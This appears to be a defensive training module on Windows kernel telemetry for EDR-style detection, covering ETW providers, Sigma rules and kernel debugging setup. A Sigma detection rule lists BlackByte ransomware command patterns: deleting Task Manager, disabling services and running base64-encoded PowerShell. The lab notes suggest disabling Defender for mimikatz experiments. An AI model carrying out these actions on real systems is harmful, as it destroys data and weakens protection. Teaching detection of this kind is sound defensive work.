<!-- htb-academy-module: 303 -->

# Introduction

Security solution vendors, such as those developing [Endpoint Detection and Response (EDR)](https://www.microsoft.com/en-us/security/business/security-101/what-is-edr-endpoint-detection-response) tools, implement their own unique detection logic. This logic is a key differentiator between products and a major factor in industry competition. Although many telemetry sources are accessible, their coverage and granularity can differ greatly. The richer and more detailed the telemetry, the more accurate and reliable the detection logic, ultimately helping to minimize false positives.

The diagram below illustrates a small portion of an architecture focused on gathering telemetry from various sources on Windows. The two main components of the security product are the `defensive driver` operating in the kernel and the `user-mode process` attached to a service. In addition to this, the security product includes two `filtering drivers` that are also present in the kernel:

![Diagram showing a security system architecture. The "User" section includes processes like New Thread, New Process, Registry Operation, In-Memory Loaded Image, and Object Handle Creation. These interact with ETW and Agent.exe, which uses Sigma Rules and Yara for scanning. Agent.exe communicates with hooked.dll via IPC. The "Kernel" section includes Windows Kernel, Filesystem Minifilter Driver, Network Filtering Driver, and Defensive Driver. Events flow from User to Kernel, with data produced and notifications sent back to the Defensive Driver.](images/module-303-001.png)

## Telemetry Sources

The telemetry sources shown here are typical of those that an EDR can leverage to enrich its detection logic and make decisions regarding the legitimacy of a process, an action, or any system event. All of these entities provide telemetry data to the agent, which is responsible for making the final decision. Here, we can identify several entities:

- Kernel notifications are delivered to a `defensive driver` through registered notification callbacks. These allow the driver to be notified when critical events occur, such as on `thread or process creation`, `in-memory image loading/mapping`, `handle operations on objects`, or `registry modifications`.

- The defensive driver can also initiate the `injection of a DLL` into certain newly created processes in order to intercept critical user-mode API calls that are commonly used in malicious activities. This injection is typically carried out through `Kernel Asynchronous Procedure Call (KAPC)`. While once widely used, this method is becoming less popular due to its user-mode nature, which makes it fragile by design.

- The security agent also relies on `knowledge bases`, including `Yara` and `Sigma` rules, which are most often decentralized. These rule sets are leveraged at runtime to scan memory images or process behavior, allowing the agent to correlate telemetry data with known indicators or behavioral patterns.

- `ETW (Event Tracing for Windows)` is a rich and powerful telemetry source that covers a wide range of events in Windows. Depending on its detection logic, a consumer can subscribe to various `ETW providers` to collect relevant information and enrich the telemetry that makes up its detection logic.

- A `Network Filtering Driver` operating at the [`NDIS`](https://en.wikipedia.org/wiki/Network_Driver_Interface_Specification) layer is responsible for capturing and dispatching data related to network traffic. It can also `filter`, `interrupt`, or `block` traffic. This driver enriches telemetry with network information, enhancing detection accuracy by correlating with threat intelligence sources, such as databases of known malicious IP addresses, like command and control servers or known phishing domains.

- A `File System Filtering` driver that monitors and controls file systems activity on Windows, specifically [`NTFS`](https://en.wikipedia.org/wiki/NTFS), which stands for NT File System, and [Named Pipes](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipes) monitoring through the Named Pipe File System (`NPFS`). This type of driver can monitor `files` that are `created`, `opened`, `modified`, `deleted`, and more, making it very useful for analyzing the activity of an attacker or a malicious process interacting with the file system. It can also monitor operations related to `pipe objects`, an `Interprocess Communication Mechanism (IPC)` [frequently used by certain malicious artifacts](https://www.atomicredteam.io/atomic-red-team/atomics/T1559), such as during privilege escalation.

Easily recognizable malicious behavior does not always require deep analysis of telemetry data. In many cases, simple implementations are sufficient to detect multiple behavior variations. These are the techniques we will focus on throughout this module, which introduces and gradually reveals the various capacities of the Windows kernel when it comes to providing telemetry for defensive purposes.

## Detection Rules

More complex behaviors may require a `behavior description language`, such as `Sigma` rules. For better understanding, let us consider a concrete example. The following Sigma rules are designed to detect activity associated with the [BlackByte ransomware](https://www.microsoft.com/en-us/security/blog/2023/07/06/the-five-day-job-a-blackbyte-ransomware-intrusion-case-study/). They originate from the [Sigma project repository](https://github.com/SigmaHQ/sigma/blob/85fd5958bcccdf12984ab5cc9230fcaf2d42c1e0/rules/windows/registry/registry_set/registry_set_blackbyte_ransomware.yml) on GitHub. 

### Detection based on Registry Operations

The first rule mentioned below aims to identify registry operations that are similar to those performed by the ransomware:

```yaml
title: Blackbyte Ransomware Registry
id: 83314318-052a-4c90-a1ad-660ece38d276
status: test
description: BlackByte set three different registry values to escalate privileges and begin setting the stage for lateral movement and encryption
references:
    - https://redcanary.com/blog/blackbyte-ransomware/?utm_source=twitter&utm_medium=social
    - https://www.trustwave.com/en-us/resources/blogs/spiderlabs-blog/blackbyte-ransomware-pt-1-in-depth-analysis/
author: frack113
date: 2022-01-24
modified: 2023-08-17
tags:
    - attack.defense-evasion
    - attack.t1112
logsource:
    category: registry_set
    product: windows
detection:
    selection:
        TargetObject:
            - HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\LocalAccountTokenFilterPolicy
            - HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLinkedConnections
            - HKLM\SYSTEM\CurrentControlSet\Control\FileSystem\LongPathsEnabled
        Details: DWORD (0x00000001)
    condition: selection
falsepositives:
    - Unknown
level: high
```

The rule defines a detection pattern based on the modification of three registry key values, setting them to `0x1`. Such registry changes can be detected at two levels: either by leveraging kernel callbacks to be notified each time a registry operation occurs, or through a dedicated ETW provider such as `Microsoft-Windows-Kernel-Registry`. The agent can collect this data via the callback, detect that the registry behavior matches that of BlackByte's activity, and improve its detection accuracy by identifying additional behaviors specific to the ransomware. This also helps reduce the risk of `false positives`, which is an important aspect when automating detection tactics.

### Detection based on Process Creation Activity

The [second `Sigma` rule](https://github.com/SigmaHQ/sigma/blob/85fd5958bcccdf12984ab5cc9230fcaf2d42c1e0/deprecated/windows/pipe_created_psexec_pipes_artifacts.yml) aims to detect potential BlackByte activity by identifying suspicious command line patterns and behaviors commonly associated with its execution, such as `disabling system utilities`, `decoding base64 commands`, or launching processes from `unusual directories`:

```yaml
title: Potential BlackByte Ransomware Activity
id: 999e8307-a775-4d5f-addc-4855632335be
status: test
description: Detects command line patterns used by BlackByte ransomware in different operations
references:
    - https://redcanary.com/blog/blackbyte-ransomware/
author: Florian Roth (Nextron Systems)
date: 2022-02-25
modified: 2023-02-08
tags:
    - attack.execution
    - attack.defense-evasion
    - attack.impact
    - attack.t1485
    - attack.t1498
    - attack.t1059.001
    - attack.t1140
    - detection.emerging-threats
logsource:
    category: process_creation
    product: windows
detection:
    selection_1:
        Image|startswith: 'C:\Users\Public\'
        CommandLine|contains: ' -single '
    selection_2:
        CommandLine|contains:
            - 'del C:\Windows\System32\Taskmgr.exe'
            - ';Set-Service -StartupType Disabled $'
            - 'powershell -command "$x =[System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('
            - ' do start wordpad.exe /p '
    condition: 1 of selection_*
falsepositives:
    - Unknown
level: high
```

The goal of a security product relying on this rule is to inspect both the `path` and `command line` of certain processes. Specifically, we want to check if a process is launched from the `C:\Users\Public\` directory and whether its command line contains specific strings. To achieve this, we can simply rely on the `Microsoft-Windows-Kernel-Process` ETW Provider or leverage a process creation `notification callback at the kernel level`. 

The following structure is an example of returned data when such a callback is triggered; it contains the `CommandLine` member, which informs the agent about the command line of the newly created process, as well as the `FileObject` member, which provides its location under the file system. 

```cpp
typedef struct _PS_CREATE_NOTIFY_INFO {
  SIZE_T              Size;
  union {
    ULONG Flags;
    struct {
      ULONG FileOpenNameAvailable : 1;
      ULONG IsSubsystemProcess : 1;
      ULONG Reserved : 30;
    };
  };
  HANDLE              ParentProcessId;
  CLIENT_ID           CreatingThreadId;
  struct _FILE_OBJECT *FileObject;      <---
  PCUNICODE_STRING    ImageFileName;
  PCUNICODE_STRING    CommandLine;      <---
  NTSTATUS            CreationStatus;
} PS_CREATE_NOTIFY_INFO, *PPS_CREATE_NOTIFY_INFO;
```

This data is then processed by the agent, which maps it against the Sigma rule and decides what action to take next depending on its detection logic. 

In addition to that, the command `del C:\Windows\System32\Taskmgr.exe` explicitly implies an attempt to delete the `Windows Task Manager`. This is a `File System operation` of type `deletion`, which can be detected, reported, and `filtered` using a File System filtering driver.

In short, the agent `correlates` all available data and `contextual` information to determine whether a threat is present. A match with a rule or set of rules may not immediately be fatal for a process. Instead, the security product will incrementally increase the process’s ``risk level`` until it reaches a defined threshold, at which point the product’s logic will classify the process as malicious and decide to terminate and report it.

Increasingly, vendors are also leveraging artificial intelligence to enhance their detection logic. However, the effectiveness of these models depends heavily on the ``quality`` of the telemetry data that is constantly used for training them. If the telemetry data lacks `depth`, `accuracy`, or `diversity`, the models will likely struggle to identify complex or emerging threats.

---

## MITRE D3FEND Mappings

Throughout this module, we will also map the defensive methods we implement to the [MITRE D3FEND](https://d3fend.mitre.org/) matrix. Here are some of the mapped defensive techniques that will be covered:

- `Process Spawn Analysis` (D3-PSA)
- `Shadow Stack Comparisons` (D3-SSC)
- `System Call Analysis` (D3-SCA)
- `Process Self-Modification Detection` (D3-PSMD)
- `File Hashing` (D3-FH)
- `File Integrity Monitoring` (D3-FIM)
- `Connection Attempt Analysis` (D3-CAA)
- `IPC Traffic Analysis` (D3-IPCTA)
- `File Content Analysis` (D3-FCOA)
- `File Access Pattern Analysis` (D3-FAPA)
- `System File Analysis` (D3-SFA)
- `Process Code Segment Verification` (D3-PCSV)
- `Process Lineage Analysis` (D3-PLA)
- `Memory Boundary Tracking` (D3-MBT)
- `Network Traffic Filtering` (D3-NTF)
- `Inbound Traffic Filtering` (D3-ITF)
- `Outbound Traffic Filtering` (D3-OTF)

For each defensive technique mapped to MITRE D3FEND, we can view the corresponding MITRE ATT&CK techniques it aims to address. For instance, with the defensive technique [Process Self-Modification Detection (D3-PSMD)](https://d3fend.mitre.org/technique/d3f:ProcessSelf-ModificationDetection/), we can see the associated ATT&CK TTPs that it helps detect or mitigate.

![Chart of related ATT&CK techniques linked to the defensive technique "d3f:ProcessSelf-ModificationDetection." Categories include Privilege Escalation, Persistence, Defense Evasion, Credential Access, Execution, Discovery, and Lateral Movement, with specific techniques listed under each. Mappings are experimental and will improve with knowledge graph growth.](images/module-303-004.jpg)

Take the time to review the description of each defensive technique in the MITRE D3FEND matrix that we will map to the implementations covered in this module. Each entry includes the related MITRE ATT\&CK techniques, offering a clear view of the threats being addressed. These entries also provide real-world examples. For instance, the entry for the Process Doppelgänging technique includes a detailed explanation, associated ATT&CK mappings, and real-world usage scenarios:

![MITRE ATT&CK page on Process Doppelgänging. Lists techniques like Execution Hijacking and Process Doppelgänging. Procedure examples include Bazar, Leafminer, and SynAck, each with descriptions of their malicious activities. Mitigation example is Behavior Prevention on Endpoint, which blocks process injection based on behavior patterns.](images/module-303-003.png)

---

## Module Labs

Two target machines are provided in the lab environment for this module. Both are pre-configured `Windows 10 22H2` virtual machines running in [test signing mode](https://learn.microsoft.com/en-us/windows-hardware/drivers/install/the-testsigning-boot-configuration-option) so that drivers can be loaded without having to be signed:

1. **Development Machine** (`ACADEMY-KERNELTELEM-DEV`): This refers to the development machine used to perform kernel debugging on the test machine. It is the one being referred to whenever "development machine" is mentioned. This machine includes tools such as `Visual Studio`, `WinDbg`, `IDA`, `System Informer`, and `ETW Explorer`. This is the machine that will be used for developing defensive kernel drivers and artifacts that interact with ETW. All tools and artifacts related to this machine are located in its `C:\Kernel-Telemetry-Dev` directory.

2. **Testing Machine** (`ACADEMY-KERNELTELEM-TEST`): This is the test machine, where we will deploy and test defensive drivers along with all related artifacts. It comes with `System Informer` and `WinDbg` pre-installed. All tools and artifacts related to this machine are located in the `C:\Kernel-Telemetry-Test` directory.

![Questions section with targets listed as IP addresses and names: "10.129.x.x (ACADEMY-KERNELTELEM-DEV)" and "10.129.x.x (ACADEMY-KERNELTELEM-TEST)." Life left is 111 minutes. Options to add time or terminate are available.](images/module-303-002.png)

Therefore, when referring to a file or artifact located in `C:\Kernel-Telemetry-Dev\`, it will be understood to be on the development machine; if it is in `C:\Kernel-Telemetry-Test\`, it will be assumed to be on the test machine.

You will have access to the complete source code for all examples demonstrated in this module, organized into individual projects under two Visual Studio solutions on the development machine:

* `ETW-Artefacts`: located at `C:\Kernel-Telemetry-Dev\ETW-Artefacts\ETW-Artefacts.sln`, containing all projects related to ETW-related projects.
* `Kernel-Telemetry-Drivers`: located at `C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers.sln`, which includes all driver-related projects.

Note that this module assumes [familiarity with WinDbg and the basics of Windows kernel debugging](https://academy.hackthebox.com/course/preview/introduction-to-dynamic-analysis-with-windbg).

#### Utils.h Header Files

The `development` machine include both a `user-mode` and a `kernel-mode` version of a header file named `utils.h`.

* The user-mode version is located at `C:\Kernel-Telemetry-Dev\utility\user-mode\utils.h`
* The kernel-mode version is located at `C:\Kernel-Telemetry-Dev\utility\kernel-mode\utils.h`

This header file contains `all` the utility `functions`, `undocumented structure definitions`, `structure offsets`, and `third-party helpers` required across all source code examples in this module.

It will be copied into each project and included at the beginning of the code examples:

```cpp
#include "utils.h"
```

#### Windows Defender

Since this module analyzes both user-mode and kernel-mode components of Windows Defender, the antivirus is intentionally left enabled in the provided lab environments. As a result, it is recommended to disable real-time protection before conducting experiments with tools such as `mimikatz.exe`.

Exceptions have been configured for the folders `C:\Kernel-Telemetry-Dev` and `C:\Kernel-Telemetry-Test`, so transferring files into these directories will not trigger any alerts, even if Windows Defender is active.


---

## Enabling Kernel Debugging on the Testing machine 

You must follow the following steps in order to make the test machine's kernel debuggable.

1. On the `DEV` machine, open WinDbg -> File -> Start Debugging -> Attach to kernel, then connect WinDbg via KDNET using port `50000` and the key `f.f.f.f`:

![WinDbg interface for starting debugging. Options include launching executables, attaching to processes, and opening files. "Attach to kernel" is selected. Connection settings show port number 50000, key, and optional target IP. "OK" button is highlighted.](images/module-303-005.png)

Once this is completed, WinDbg will enter a waiting state, as the `TEST` machine is not debuggable yet.

2. On the `TEST` machine, enable debugging with `bcdedit` and restart the machine:

```shell
C:\> bcdedit /debug on

C:\> shutdown /r /t 0
```

3. Once the `TEST` machine reboots, the first connection will take around 2-3 minutes to be established, this waiting time is `normal`. After this delay, the debugger will display the output below.	Up to this point, you still cannot connect to the test machine via RDP. This is expected, as the RDP service has not started yet.

```shell
************* Path validation summary **************
Response                         Time (ms)     Location
Deferred                                       srv*
Symbol search path is: srv*
Executable search path is:
Windows 10 Kernel Version 19041 MP (1 procs) Free x64
Edition build lab: 19041.1.amd64fre.vb_release.191206-1406
Kernel base = 0xfffff807`12600000 PsLoadedModuleList = 0xfffff807`1322a2b0
System Uptime: 0 days 0:01:09.620
```

4. Then wait 2-3 minutes for the second connection to be established, i.e. until the message "Refreshing KD connection" appears:

```shell
<SNIP>
System Uptime: 0 days 0:01:09.620
KDTARGET: Refreshing KD connection
```

5. Once this message appears, it means the test machine's kernel is `successfully` being debugged. You can now connect to it via RDP.

Generally, the process of enabling debugging on the test machine takes between 5 and 8 minutes.

All debugging operations in this module will be conducted exclusively through remote debugging using KDNET, and you will not need to perform local debugging at any point.

#### Remote Kernel Debugging Output

Once the test machine is configured in debug mode and started, we can debug its kernel using WinDbg.

Kernel debugging needs to be enabled to view the output from our drivers (e.g., messages printed with [DbgPrint](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-dbgprint)). To do this, we simply set the `KD_DEFAULT_MASK` constant to `0xFF` whenever we want to activate it:

```shell
0: kd> ed KD_DEFAULT_MASK 0xFF
```

To `disable` debugging output, we can reset the mask to `0` as follows:

```shell
0: kd> ed KD_DEFAULT_MASK 0x00
```

<div class="alert alert-danger fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i> Kernel Debugging output can significantly degrade performance, so avoid enabling it and printing messages for high-frequency operations. For example, registry accesses occur very frequently and can reach up to around 20,000 per minute. If you intercept each access and print a debug message for it, the system will become so slow that it will become unusable, requiring to <u>disable</u> kernel debugging output.
</div>

When designing kernel-mode drivers, we will often use [`DbgPrint`](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-dbgprint) to send messages to the debugger, such as displaying information about detected TTPs.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Note: If needed, the debugging symbols (PDB files) for the relevant modules are located under the <code>C:\Symbols</code> directory on the development machine.
        </p>
    </div>
</div>


# Event Tracing for Windows (ETW)

## Introduction

Process evasion and stealth techniques have advanced greatly, and detection software must keep pace with this evolution by developing new detection techniques. These techniques are based on various metrics derived from different sources at several levels.

For instance, an Endpoint Detection & Response (EDR) product will collect metrics from several sources, process them according to its detection logic, and `correlate them to establish a recognition of a TTP (Technique, Tactic, and Procedure)`. An example of a notable user-mode data source, and probably the best-known, is hooked APIs, [particularly those at the `ntdll.dll` level](https://git.culbertreport.com/posts/Ever-wondered-how-AV-knows/). These hooks enable the EDR to trace the flow of system calls, and access the contents of their parameters, enabling them to be analyzed. An EDR will hook a system call such as [`NtWriteVirtualMemory`](https://ntdoc.m417z.com/ntwritevirtualmemory), and each time a process invokes it, the `Buffer` parameter will be analyzed to establish whether it contains malicious data. However, this technique is subject to a number of workarounds, such as [direct/indirect system calls](https://redops.at/en/blog/direct-syscalls-vs-indirect-syscalls), and EDR manufacturers are well aware of this. 
Thus, EDRs and other security solutions are increasingly moving away from user-land hooks, which are fragile and increasingly circumventable, in favor of kernel-level detection methodologies. 

Microsoft has understood the importance of the data collected by EDRs via their hooks, such as virtual memory management or thread creation related data, and now provides security software developers with this same data via ETW feeds as an alternative, so that developers can have access to this data without having to invasively attach hooks to native DLLs. 

## ETW General Concepts

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the target (VM), we can locate the samples and tools at the following paths:</u>

- **ETW Explorer.exe**: `C:\Kernel-Telemetry-Dev\Tools\EtwExplorer\EtwExplorer.exe`

---


Event Tracing for Windows (ETW) is a powerful `built-in logging mechanism` in the Windows operating system, highly valued by security software due to its ability to provide detailed and real-time telemetry on system activities. Four main elements make up the architecture of Event Tracing for Windows: `Controllers`, `Providers`, `Consumers`, and `Sessions`.

![Diagram of an event logging system. Controllers manage sessions, which include events like Event 1, Event 2, and Event n. Providers supply events to sessions. Events are logged into log files and consumed by sessions for real-time processing.](images/module-303-006.png)

`Controller`: The controller is responsible for managing the trace sessions. `It can start, stop, and configure these sessions, as well as enable or disable providers`. It can also manage the size of the buffer or obtain execution statistics of a session. Essentially, the controller orchestrates the entire tracing process. [logman.exe](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/logman) is an example of a controller.

`Provider`: This is the software component `responsible for generating events`. Providers can be part of the operating system, applications, drivers, or the Windows kernel itself. They emit events that describe various activities or states within the system. A provider is identified by `a unique GUID` assigned to it.


We can list all the available providers within the system using the `logman query providers` command:

```shell
C:\> logman query providers

Provider                                 GUID
-------------------------------------------------------------------------------
ACPI Driver Trace Provider               {DAB01D4D-2D48-477D-B1C3-DAAD0CE6F06B}
Active Directory Domain Services: SAM    {8E598056-8993-11D2-819E-0000F875A064}
Active Directory: Kerberos Client        {BBA3ADD2-C229-4CDB-AE2B-57EB6966B0C4}
Active Directory: NetLogon               {F33959B4-DBEC-11D2-895B-00C04F79AB69}

<SNIP>
```

We can obtain informations about a specific provider by using the `logman query providers <Provider Name>` command:

```shell
C:\> logman query providers Microsoft-Windows-Kernel-Process

Provider                                 GUID
-------------------------------------------------------------------------------
Microsoft-Windows-Kernel-Process         {22FB2CD6-0E7B-422B-A0C7-2FAD1FD0E716}

Value               Keyword             Description
-------------------------------------------------------------------------------
0x0000000000000010  WINEVENT_KEYWORD_PROCESS
0x0000000000000020  WINEVENT_KEYWORD_THREAD
0x0000000000000040  WINEVENT_KEYWORD_IMAGE
0x0000000000000080  WINEVENT_KEYWORD_CPU_PRIORITY
0x0000000000000100  WINEVENT_KEYWORD_OTHER_PRIORITY
0x0000000000000200  WINEVENT_KEYWORD_PROCESS_FREEZE
0x0000000000000400  WINEVENT_KEYWORD_JOB
0x0000000000000800  WINEVENT_KEYWORD_ENABLE_PROCESS_TRACING_CALLBACKS
0x0000000000001000  WINEVENT_KEYWORD_JOB_IO
0x0000000000002000  WINEVENT_KEYWORD_WORK_ON_BEHALF
0x0000000000004000  WINEVENT_KEYWORD_JOB_SILO
0x8000000000000000  Microsoft-Windows-Kernel-Process/Analytic

Value               Level                Description
-------------------------------------------------------------------------------
0x04                win:Informational    Informations

PID                 Image
-------------------------------------------------------------------------------
0x00000000
```

The command `logman query providers -pid 3632` lists the ETW providers that the process with PID `3632` has registered via [EventRegister](https://learn.microsoft.com/en-us/windows/win32/api/evntprov/nf-evntprov-eventregister). This registration indicates that the process is capable of emitting events through these providers. However, this does not confirm that the process is actively sending data to these providers.
	
```shell
C:\> logman query providers -pid 3632

Provider                                 GUID
-------------------------------------------------------------------------------
Microsoft-Antimalware-Protection         {E4B70372-261F-4C54-8FA6-A5A7914D73DA}
Microsoft-Antimalware-Scan-Interface     {2A576B87-09A7-520E-C21A-4942F0271D67}
Microsoft-IEFRAME                        {5C8BB950-959E-4309-8908-67961A1205D5}
Microsoft-Windows-Application-Experience {EEF54E71-0661-422D-9A98-82FD4940B820}
Microsoft-Windows-AppModel-Runtime       {F1EF270A-0D32-4352-BA52-DBAB41E1D859}

<SNIP>
```

`Consumer`: Consumers are `applications or tools that receive and process the events generated by providers`. They can read events in real-time or from log files from one or more sessions. Consumers use these events for tasks like security monitoring, debugging, performance monitoring, or system diagnostics. The `Windows Event Viewer` or `Windows Performance Analyzer (WPA)`, for instance, are active consumers, collecting and logging data from several different providers.

`Event Trace Session`: It is a session that records events from one or more providers. It acts as a buffer, storing the events until they are processed by a consumer. Each session can be configured to log events to a file or deliver them in real-time. The following command lists all current sessions within the system:
	

```shell
C:\> logman query -ets

Data Collector Set                      Type                          Status
-------------------------------------------------------------------------------
Circular Kernel Context Logger          Trace                         Running
Eventlog-Security                       Trace                         Running
DiagLog                                 Trace                         Running
Diagtrack-Listener                      Trace                         Running
EventLog-Application                    Trace                         Running
EventLog-System                         Trace                         Running
LwtNetLog                               Trace                         Running
Microsoft-Windows-Rdp-Graphics-RdpIdd-Trace Trace                         Running
NetCore                                 Trace                         Running
NtfsLog                                 Trace                         Running
RadioMgr                                Trace                         Running
UBPM                                    Trace                         Running
WdiContextLog                           Trace                         Running
WiFiSession                             Trace                         Running

<SNIP>
```

We can also list all the providers a session is subscribed to using the `logman query <SessionName> -ets` command:

```shell
C:\> logman query "EventLog-System" -ets

Name:                 EventLog-System
Status:               Running
Root Path:            %systemdrive%\PerfLogs\Admin
Segment:              Off
Schedules:            On
Segment Max Size:     100 MB

Name:                 EventLog-System\EventLog-System
Type:                 Trace
Append:               Off
Circular:             Off
Overwrite:            Off
Buffer Size:          64
Buffers Lost:         0
Buffers Written:      172
Buffer Flush Timer:   1
Clock Type:           System
File Mode:            Real-time

Provider:
Name:                 Microsoft-Windows-FunctionDiscoveryHost
Provider Guid:        {538CBBAD-4877-4EB2-B26E-7CAEE8F0F8CB}
Level:                255
KeywordsAll:          0x0
KeywordsAny:          0x8000000000000000 (System)
Properties:           65
Filter Type:          0

Provider:
Name:                 Microsoft-Windows-Subsys-SMSS
Provider Guid:        {43E63DA5-41D1-4FBF-ADED-1BBED98FDD1D}
Level:                255
KeywordsAll:          0x0
KeywordsAny:          0x4000000000000000 (System)
Properties:           65
Filter Type:          0

<SNIP>
```

There are APIs provided by Microsoft that allow us to subscribe to a provider, such as `EnableTrace`, `StartTrace`, `ControlTrace`, and so on. 
Most ETW-related functions are defined within the `evntrace.h` header file. For the continuation of this module, we won't be using these functions directly, but rather a `wrapper` around them, which will enable us to write clearer and simpler code.

---

## What is an ETW Kernel Provider?

A kernel ETW provider is a provider that supplies system data generated directly by the kernel. In other words, this data is injected into the ETW feed `by the kernel itself`. This makes the provider less susceptible to tampering compared to user-mode providers, which can have the functions they use to generate ETW data (such as [EtwEventWrite](https://learn.microsoft.com/en-us/windows/win32/devnotes/etweventwrite)) `modified`, [`tampered with`](https://github.com/Mr-Un1k0d3r/AMSI-ETW-Patch), or `hooked`. Thus, in order to tamper with a kernel provider and restrict it, such as by nullifying the handle to the provider, an attacker must have access to the kernel, for instance, through a vulnerable driver. 


<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">In order to interact with a kernel ETW provider and consume its data, a program must run with admin privileges. Later in this section, we will see how to enforce this requirement within Visual Studio.</p>
    </div>
</div>

Most kernel providers have names that begin with "`Microsoft-Windows-Kernel-"`. We can list them using [ETW Explorer](https://github.com/zodiacon/EtwExplorer).

![ETW Provider selection window showing a search for "Microsoft-Windows-Kernel." Lists providers like Kernel-Acpi, Kernel-AppCompat, and others, each with a corresponding GUID. Option to close the current manifest is checked.](images/module-303-007.png)

From a monitoring and event interception perspective, working with a kernel provider can yield highly valuable and detailed information. Take the example of the `Microsoft-Windows-Kernel-Audit-API-Calls` provider, where each event corresponds to the invocation of a specific kernel function. This mapping can be clearly seen by inspecting its [XML manifest](https://github.com/repnz/etw-providers-docs/blob/master/Manifests-Win10-17134/Microsoft-Windows-Kernel-Audit-API-Calls.xml) with resolved symbols:

```xml
<events>
  <event value="1" symbol="KERNEL_AUDIT_API_PSSETLOADIMAGENOTIFYROUTINE" version="0" task="task_0" level="win:Informational" template="KERNEL_AUDIT_API_PSSETLOADIMAGENOTIFYROUTINEArgs"/>
  <event value="2" symbol="KERNEL_AUDIT_API_TERMINATEPROCESS" version="0" task="task_0" level="win:Informational" template="KERNEL_AUDIT_API_TERMINATEPROCESSArgs"/>
  <event value="3" symbol="KERNEL_AUDIT_API_CREATESYMBOLICLINKOBJECT" version="0" task="task_0" level="win:Informational" template="KERNEL_AUDIT_API_CREATESYMBOLICLINKOBJECTArgs"/>
  <event value="4" symbol="KERNEL_AUDIT_API_SETCONTEXTTHREAD" version="0" task="task_0" level="win:Informational" template="KERNEL_AUDIT_API_SETCONTEXTTHREADArgs"/>
  <event value="5" symbol="KERNEL_AUDIT_API_OPENPROCESS" version="0" task="task_0" level="win:Informational" template="KERNEL_AUDIT_API_OPENPROCESSArgs"/>
  <event value="6" symbol="KERNEL_AUDIT_API_OPENTHREAD" version="0" task="task_0" level="win:Informational" template="KERNEL_AUDIT_API_OPENTHREADArgs"/>
  <event value="7" symbol="KERNEL_AUDIT_API_IOREGISTERLASTCHANCESHUTDOWNNOTIFICATION" version="0" task="task_0" level="win:Informational" template="KERNEL_AUDIT_API_IOREGISTERSHUTDOWNNOTIFICATIONArgs"/>
  <event value="8" symbol="KERNEL_AUDIT_API_IOREGISTERSHUTDOWNNOTIFICATION" version="0" task="task_0" level="win:Informational" template="KERNEL_AUDIT_API_IOREGISTERSHUTDOWNNOTIFICATIONArgs"/>
</events>
```

We will explore in more detail later how to interpret and work with manifests using C/C++. Here is a mapping table showing the correspondence between some of these events and the specific kernel function call they refer to:

| Event Symbol                                             | Corresponding Windows Function             |
|----------------------------------------------------------|--------------------------------------------|
| KERNEL_AUDIT_API_PSSETLOADIMAGENOTIFYROUTINE             | `PsSetLoadImageNotifyRoutineEx`              |
| KERNEL_AUDIT_API_TERMINATEPROCESS                        | `PspLogAuditTerminateRemoteProcessEvent`                         |
| KERNEL_AUDIT_API_CREATESYMBOLICLINKOBJECT                | `NtCreateSymbolicLinkObject`                       |
| KERNEL_AUDIT_API_SETCONTEXTTHREAD                        | `NtSetContextThread`                         |
| KERNEL_AUDIT_API_OPENPROCESS                             | `PsOpenProcess`                              |
| KERNEL_AUDIT_API_OPENTHREAD                              | `PsOpenThread`                               |

These same functions can be found by reversing the kernel and examining the cross-references to the provider's handle, namely `EtwApiCallsProvRegHandle`:

![Cross-references to EtwApiCallsProvRegHandle. Lists functions like PsOpenProcess, PsOpenThread, and others with addresses and assembly instructions, such as "mov rcx, cs:EtwApiCallsProvRegHandle; RegHandle."](images/module-303-008.png)

This provider enables notifications when certain notable kernel routines are called, such as [NtSetContextThread](https://ntdoc.m417z.com/ntsetcontextthread). This function is triggered via the system call `ntdll!NtSetContextThread` and may suggest that a context switch is taking place, a behavior commonly observed in [Thread Hijacking attacks](https://www.ired.team/offensive-security/code-injection-process-injection/injecting-to-remote-process-via-thread-hijacking). In such scenarios, attackers inject shellcode into the memory of a remote process and manipulate the context of one of its threads to redirect its instruction pointer (`RIP`) toward the injected shellcode. `NtSetContextThread` calls `EtwWrite` to push the event data to the provider-specific handle at the very end of its execution, regardless of its result:

```cpp
__int64 __fastcall NtSetContextThread(void *a1, __int64 a2)
{

  <SNIP>
  
  UserData.Reserved = 0;
  UserData.Ptr = (unsigned __int64)&Thread;
  LODWORD(Thread) = v5;
  UserData.Size = 4;
  EtwWrite(EtwApiCallsProvRegHandle, &KERNEL_AUDIT_API_SETCONTEXTTHREAD, 0i64, 1u, &UserData);
  return (unsigned int)v5;
}
```

All registered kernel ETW providers can be observed by looking at `EtwpInitialize`, which sequentially calls `EtwRegister` to initialize their handles using their respective GUIDs. The variables that hold each provider’s GUID are usually quite explicit about their nature:


```cpp
__int64 __fastcall EtwpInitialize(int a1)
{
  
    <SNIP>

    EtwRegister(&KernelProvGuid, EtwpKernelProvEnableCallback, 0LL, &EtwKernelProvRegHandle);
    TlgRegisterAggregateProvider(&dword_140C02BF0);
    EtwRegister(&PsProvGuid, EtwpCrimsonProvEnableCallback, 1LL, &EtwpPsProvRegHandle);
    TlgRegisterAggregateProviderEx(&dword_140C02BB8, EtwpTraceLoggingProvEnableCallback, &PsProvTraceLoggingGuid);
    EtwRegister(&NetProvGuid, EtwpCrimsonProvEnableCallback, 0x10000LL, &EtwpNetProvRegHandle);
    EtwRegister(&DiskProvGuid, EtwpCrimsonProvEnableCallback, 256LL, &EtwpDiskProvRegHandle);
    EtwRegister(&FileProvGuid, EtwpCrimsonProvEnableCallback, 0x2000000LL, &EtwpFileProvRegHandle);
    EtwRegister(&RegistryProvGuid, EtwpRegTraceEnableCallback, 0LL, &EtwpRegTraceHandle);
